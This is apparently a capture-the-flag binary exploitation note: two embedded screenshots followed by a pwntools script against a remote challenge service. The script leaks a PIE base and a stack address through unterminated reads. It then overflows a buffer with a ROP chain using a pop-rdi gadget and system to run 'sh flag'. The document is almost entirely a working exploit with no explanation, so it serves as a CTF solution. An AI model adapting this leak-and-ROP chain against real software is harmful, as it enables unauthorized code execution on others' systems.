

![Pasted image 20260913200934.png](<../content/binary/pwn新学习方案知识库/图片/Pasted image 20260913200934.png>)

![Pasted image 20260913200941.png](<../content/binary/pwn新学习方案知识库/图片/Pasted image 20260913200941.png>)


```python
from pwn import *

context.arch='amd64'
# context.arch='i386'
context.os='linux'
context.log_level='debug'

p=process('./d')
e=ELF('./d')

p=remote("b5321cf532c1d981889b7dc0.tcp-ctf2.dasctf.com", 9999, ssl=True, sni="b5321cf532c1d981889b7dc0.tcp-ctf2.dasctf.com")
p.recvuntil(b'give me your name: ')
payload=b'a'*(0x18-1)+b'b'
p.sendline(payload)
p.recvuntil('b')
base=u64(p.recv(6).ljust(8,b'\x00'))-0x120a
print(hex(base))
# gdb.attach(p)
p.recvuntil(b'give me your age: ')
p.send(cyclic(0x20))
p.recvuntil(b'aaaabaaacaaadaaaeaaafaaagaaahaaa')
rbp=u64(p.recvuntil(b'\n',drop=True).ljust(8,b'\x00'))-0x10
print(hex(rbp))

rdi=0x0000000000001423+base
system_addr=0x129D+base
p.recvuntil(b'you are a girl ?\nsusu give me your wechat number: ')
payload=b'sh flag\x00'.ljust(0x20,b'a')+p64(rbp)+p64(rdi)+p64(rbp-0x20)+p64(system_addr)
p.send(payload)

p.interactive()

```